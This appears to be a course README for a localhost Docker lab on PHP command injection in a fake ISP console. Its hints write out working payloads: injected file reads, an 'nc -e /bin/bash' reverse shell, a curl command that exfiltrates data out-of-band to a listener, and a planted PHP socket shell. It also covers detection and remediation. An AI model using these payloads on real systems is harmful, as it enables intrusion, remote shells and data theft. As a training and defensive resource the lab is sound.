# Lab 01 — RCE / Command Injection

> **Course mapping:** *Web Pentesting Advanced — "Shells / Exploiting RCE"* (Johan Caluwé).
> Everything the lecture demonstrates is reproduced here as one realistic target:
> GET-based RCE, POST-based RCE, reverse shell (sub-shell of the web process),
> blind / out-of-band RCE, detection, and remediation.

---

## 🎬 Scenario

**NimbusNet** is a regional ISP. Its engineers use an internal **NOC Console** to
check whether hosts on the network are reachable. One of those tools shells out to
the system `ping` command and builds the command line by **gluing your input
straight onto it** — the textbook bug from the lecture:

```php
$output = shell_exec("ping -c 4 " . $_GET['host']);   // no sanitisation
```

You are a pentester with access to the console (it "sits behind the corporate
VPN", so there's no login). Your job: prove how far that one bug goes.

---

## 🧱 What's in the box

| Service | URL | Role |
|---|---|---|
| **web** — NimbusNet NOC Console | `http://127.0.0.1:8088` | The vulnerable target |
| **collaborator** — OOB listener | `http://127.0.0.1:9001` | Offline stand-in for interactsh / Burp Collaborator (for the blind lab) |

Vulnerable endpoints (each maps to a lecture slide):

| Page | Method | Lecture equivalent |
|---|---|---|
| `/diagnostics.php` | GET | `rce-GET.php` |
| `/tools.php` | POST | `rce-POST.php` |
| `/healthcheck.php` | POST | blind / out-of-band RCE (interactsh slide) |

Reverse-shell variants both start from that same injection:

| Technique | Mission | Lecture equivalent |
|---|---|---|
| `nc … -e /bin/bash` subshell of Apache | **4** | *Reverse Shell: SubShell of the Apache process* |
| socket shell planted via RCE (`php/reverse_php`) | **6** | *Reverse Shell: sockets* (`msfvenom`, rename `rce.php`) |

---

## 🚀 Start the lab

**With Docker (recommended):**

```bash
cd labs/01-rce-command-injection
docker compose up --build
```

Open <http://127.0.0.1:8088>. Stop with `docker compose down`.

> **Port already in use?** This lab deliberately defaults to **8088**, not 8080,
> because the walkthrough has you run **Burp Suite** (which owns 8080). The host
> port lives in [`.env`](.env) — change `WEB_PORT` if 8088 is taken too.
Reset to a clean state with `docker compose down && docker compose up --build --force-recreate`.

**Without Docker (host / WSL / VM):**

```bash
cd labs/01-rce-command-injection
./run-without-docker.sh          # prints where the flags live in this mode
# in another terminal, for the blind lab:
python3 collaborator/server.py
```

---

## 🛡️ Safety (please read once)

This app runs **real** OS commands from untrusted input — that is the entire point.
The lab is built to keep that contained:

- Every port is published on **`127.0.0.1` only** — nothing is exposed to your LAN.
- The vulnerable code runs **inside a throwaway container**, not on your host.
- No host folders are mounted into the target.

**Do not** put this on a VPS, a shared machine, a cloud box, or anything reachable
from the internet. Treat it like live malware: local, disposable, offline.

---

## 🎯 Missions

Work top to bottom — each builds on the last. Flags look like `AWPL{...}`.
Hints are collapsed; full solutions are in [`solution/WALKTHROUGH.md`](solution/WALKTHROUGH.md)
(spoilers — try first!).

### Mission 1 — Confirm GET-based RCE  →  `flag1`
Make the **Network Diagnostics** page run a command of your choice, then read the
file **`/var/www/flags/flag1_rce.txt`** (it lives outside the web root, so you can
only reach it by running commands on the box).

<details><summary>Hint</summary>

Separate commands with `;`. The lecture's first payload is literally `8.8.8.8; id`.
In a URL, encode the spaces/`;` or just type it into the form field.
</details>

### Mission 2 — Loot the source  →  `flag2`
The app's own configuration file is in the web root but you can't read PHP source
over HTTP (the server executes it). Read it off disk instead and recover the
hard-coded secret.

<details><summary>Hint</summary>

`...; cat /var/www/html/config.php`
</details>

### Mission 3 — Same bug, POST body  →  `flag3`
Repeat the attack on **Bulk Host Check** (`/tools.php`), which only reads `POST`.
Read **`/var/www/flags/flag3_post.txt`**. Use the form, `curl -d`, or a proxy.

<details><summary>Hint</summary>

```bash
curl -s http://127.0.0.1:8088/tools.php --data-urlencode 'host=8.8.8.8; cat /var/www/flags/flag3_post.txt'
```
</details>

### Mission 4 — Pop a reverse shell  →  `flag4`
A single command at a time is clumsy. Upgrade to an **interactive reverse shell**
(the lecture's "holy grail"), then read **`/opt/noc/flag4_revshell.txt`**. Notice
which user you become and why the shell feels "naked" (no prompt, no `$PATH`).

<details><summary>Hint</summary>

Listener on your host: `nc -lvp 1337`.
Payload (Docker): `...; nc host.docker.internal 1337 -e /bin/bash`.
Then in the caught shell: `python3 -c 'import pty;pty.spawn("/bin/bash")'` to upgrade it.
</details>

### Mission 5 — Blind RCE, out-of-band  →  `flag5`
**Service Monitor** (`/healthcheck.php`) never prints command output — only
Online/Offline. Prove execution anyway and **exfiltrate
`/var/www/flags/flag5_blind.txt`** to the collaborator.

<details><summary>Hint</summary>

Make the box call back to you and smuggle the data in the URL:
`...; curl http://collaborator:9001/?d=$(cat /var/www/flags/flag5_blind.txt | base64)`
then read `docker compose logs collaborator` and base64-decode (the lecture uses
CyberChef's *From Base64*).
</details>

### Mission 6 — Socket reverse shell (no `nc -e`)  →  `flag6`
Mission 4's `nc … -e /bin/bash` is a gift that real targets rarely give — the
stock OpenBSD `netcat` has **no `-e` flag**. The lecture's answer is a **socket
shell**: generate one with `msfvenom -p php/reverse_php`, drop it in the web root
(the slides rename `rce.php` and plant `webshell.php`), and trigger it over HTTP so
it runs *inside* the web process. Do that here using the RCE you already have, then
read **`/opt/noc/flag6_socket.txt`**. Finally, compare how Mission 4 and Mission 6
look to the defender.

<details><summary>Hint</summary>

Listener: `nc -lvp 1338`. Plant a PHP socket shell via the injection (no `nc -e`):
```bash
curl -s -G http://127.0.0.1:8088/diagnostics.php --data-urlencode \
 'host=8.8.8.8; echo "<?php \$s=fsockopen(\"host.docker.internal\",1338);\$p=proc_open(\"/bin/sh -i\",array(0=>\$s,1=>\$s,2=>\$s),\$pipes);?>" > /var/www/html/update.php'
```
Then trigger it: `curl http://127.0.0.1:8088/update.php`. (With Metasploit:
`msfvenom -p php/reverse_php LHOST=host.docker.internal LPORT=1338 -f raw` instead
of the echo.) In the caught shell: `cat /opt/noc/flag6_socket.txt`.
</details>

---

## 🔵 Blue-team: detect what you just did

The lecture's defender half. From a shell on the target (or `docker compose exec web bash`):

```bash
tail -n20 /var/log/apache2/access.log      # the GET payload is sitting in the logs
ps afx                                      # see the attacker's live command tree...
netstat -n | grep ESTABLISHED              # ...and the reverse-shell socket (which ps misses once detached)
```

Questions to answer: *Why does `ps afx` show the GET/POST payload but not always
the reverse shell? Which artefact survives after the attacker disconnects? And
why does the Mission-6 socket shell hide from `ps` where the Mission-4 `nc` shell
doesn't — yet both still show up in `netstat -n | grep ESTABLISHED`?*

---

## 🟢 Remediation

A hardened drop-in replacement is in [`fixed/diagnostics.php`](fixed/diagnostics.php):
strict IP/hostname validation **+** `escapeshellarg()` **+** a fixed command template
(defense in depth). Try your Mission-1 payloads against it — they're rejected or
rendered inert.

To see it live, swap it in and reload:
```bash
docker compose exec web cp /var/www/html/../fixed/diagnostics.php /var/www/html/diagnostics.php   # if mounted
# or just read fixed/diagnostics.php and compare line-by-line with app/diagnostics.php
```

**Takeaways:** never build shell strings from user input; prefer APIs that don't
invoke a shell; validate against an allow-list; escaping is the last line, not the
first.

---

## ✅ Flag checklist

- [ ] `flag1` — GET RCE, file read outside web root
- [ ] `flag2` — read application source / hard-coded secret
- [ ] `flag3` — POST-based RCE
- [ ] `flag4` — interactive reverse shell as the web user (`nc -e` subshell)
- [ ] `flag5` — blind RCE + out-of-band exfiltration
- [ ] `flag6` — socket reverse shell planted via RCE (no `nc -e`), seen in `netstat` not `ps`
